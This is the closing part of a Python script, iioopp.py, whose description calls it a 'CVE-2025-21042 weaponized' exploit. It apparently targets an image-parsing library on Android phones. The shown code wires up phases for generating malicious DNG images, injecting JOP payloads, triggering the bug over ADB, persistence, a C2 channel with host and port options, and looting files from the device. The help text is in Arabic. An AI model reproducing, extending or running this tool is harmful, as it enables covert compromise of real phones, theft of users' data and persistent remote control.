    jw("selftest.json", {"ts": int(time.time()),
                         "mock": {"total": len(tests), "failed": fails},
                         "device": real})
    if fails:
        print(f"    {len(fails)} mock failure(s): {' '.join(fails)}")
    if real.get("status") == "fail":
        print("    device selftest FAIL")
        return 1
    return 1 if fails else 0

PH = dict(device=ph_device, discover=ph_discover, analyze=ph_analyze,
          resolve=ph_resolve, rtti=ph_rtti, vtables=ph_vtables,
          offsets=ph_offsets, fill=ph_fill, why=ph_why, census=ph_census,
          check=ph_check, dex=ph_dex, generate=ph_generate, inject=ph_inject,
          inspect=ph_inspect, validate=ph_validate, trigger=ph_trigger,
          context=ph_context, verify=ph_verify, persist=ph_persist,
          evidence=ph_evidence, c2=ph_c2, loot=ph_loot, agent=ph_agent,
          diagnose=ph_diagnose, report=ph_report, arm=ph_arm, mock=ph_mock,
          selftest=ph_selftest, arm32=ph_arm32, identity=ph_identity,
          lab=ph_lab, run=ph_run, patch=ph_patch, procid=ph_procid,
          gadgets=ph_gadgets, runs=ph_runs)
ORDER = ("device", "discover", "identity", "analyze", "resolve", "rtti",
         "generate", "validate", "dex", "check", "trigger", "context", "verify",
         "c2", "loot", "agent", "lab", "run", "procid", "gadgets", "report")
SOFT = {"rtti", "dex", "check", "trigger", "context", "verify", "evidence",
        "report", "c2", "loot", "agent", "lab", "run", "procid", "gadgets"}


def run_all(a):
    hard = set(ORDER) - SOFT
    results = []
    print("[*] selftest")
    rc = PH["selftest"](a)
    results.append(("selftest", rc))
    if rc != 0:
        print(f"[~] selftest rc={rc} — تحذير، السلسلة تكمل")
        if a.strict:
            jw("run_all.json", {"strict": True, "stopped_at": "selftest",
                                "results": results})
            return rc
    a.apply = True
    a.install = True
    for n in ORDER:
        print(f"[*] {n}")
        rc = PH[n](a)
        results.append((n, rc))
        if n == "generate":
            a.file = a.out
        if rc != 0 and (a.strict or n in hard):
            print(f"[!] stopped at {n} rc={rc}")
            jw("run_all.json", {"strict": a.strict, "stopped_at": n,
                                "results": results})
            return rc
    warn = [n for n, r in results if r]
    jw("run_all.json", {"strict": a.strict, "stopped_at": None,
                        "results": results, "warnings": warn})
    if warn:
        print(f"[~] {len(warn)} warning(s): {', '.join(warn)}")
    return 0


def main():
    global ADB, WORK
    ap = argparse.ArgumentParser(prog="iioopp.py",
                                 description="CVE-2025-21042 weaponized v12.0")
    ap.add_argument("-s", "--serial")
    ap.add_argument("-w", "--work", default="qrecon")
    ap.add_argument("cmd", nargs="?", choices=list(PH) + ["all"])
    ap.add_argument("-f", "--file")
    ap.add_argument("-o", "--out", default="IMG.dng")
    ap.add_argument("--payload", help="zip يتحقن (generate) أو opcode list (inject)")
    ap.add_argument("--cmd", dest="cmdline", help="مسار ملف فيه الأمر بدل الـ implant (@CANARY@ يُستبدل)")
    ap.add_argument("--cover", default="auto", help="مسار JPEG أو auto أو فارغ")
    ap.add_argument("--no-cover", action="store_true")
    ap.add_argument("--size", type=int, default=None,
                    help="قياس الصورة (1 = هندسة العيّنة؛ الأكبر ينقل الفرشاة لصنف آخر)")
    ap.add_argument("--plain", action="store_true", help="بلا JOP — صورة فقط")
    ap.add_argument("--libc")
    ap.add_argument("--rtti")
    ap.add_argument("--ztv")
    ap.add_argument("--name", choices=CLS)
    ap.add_argument("--jump-table")
    ap.add_argument("--jump-base")
    ap.add_argument("--jop-base")
    ap.add_argument("--set", action="append")
    ap.add_argument("--apply", action="store_true")
    ap.add_argument("--install", action="store_true")
    ap.add_argument("--strict", action="store_true")
    ap.add_argument("--no-persist", action="store_true")
    ap.add_argument("--dwell", type=int, default=30)
    ap.add_argument("--loot-paths", default=None)
    ap.add_argument("--dex-script")
    ap.add_argument("--delta-encoding", default="f32",
                    choices=("raw16", "f32"),
                    help="f32 = ما يقبله Quram (0x24+count*4)")
    ap.add_argument("--plane-mode", default="absolute", choices=("absolute", "delta"),
                    help="absolute = plane مطلق (الصحيح)؛ delta = سلوك v11.4")
    ap.add_argument("--param-layout", default="spec", choices=("spec", "legacy"))
    ap.add_argument("--mime")
    ap.add_argument("--package")
    ap.add_argument("--canary")
    ap.add_argument("--c2-host")
    ap.add_argument("--c2-port", type=int, default=8080)
    ap.add_argument("--c2-cmd")
    ap.add_argument("--agent-cmd")
    ap.add_argument("--wait", type=int, default=8)
    ap.add_argument("--budget", type=int, default=240,
                    help="سقف زمني لـ trigger بالثواني")
    ap.add_argument("--fast", action="store_true",
                    help="تخطي المصفوفة (صار الافتراضي عند --package)")
    ap.add_argument("--matrix", action="store_true",
                    help="أعد مصفوفة الـ resolver حتى مع --package")
    ap.add_argument("--uri", help="media URI جاهز بدل insert")
    ap.add_argument("--no-send", action="store_true",
                    help="اقتصر على VIEW (مسار الـ CVE)")
    ap.add_argument("--all-hits", action="store_true",
                    help="لا تتوقف عند أول إصابة")
    ap.add_argument("--no-device", action="store_true",
                    help="selftest: بلا فحص حي على الجهاز")
    ap.add_argument("--plane", type=int, help="patch: قيمة plane")
    ap.add_argument("--planes", type=int, help="patch: قيمة planes")
    ap.add_argument("--limit", type=int, default=40)
    ap.add_argument("--dex", help="run: dex بديل")
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--allow-mismatch", action="store_true")
    ap.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    a = ap.parse_args()
    if not a.cmd:
        ap.print_help()
        sys.exit(2)
    ADB, WORK = Adb(a.serial), Path(a.work)
    WORK.mkdir(exist_ok=True)
    print(f"[*] {a.cmd} (v{VERSION})")
    try:
        if a.cmd == "all":
            sys.exit(run_all(a))
        sys.exit(PH[a.cmd](a))
    except KeyboardInterrupt:
        print("\n    ^C — توقف نظيف")
        sys.exit(130)


if __name__ == "__main__":
    main()
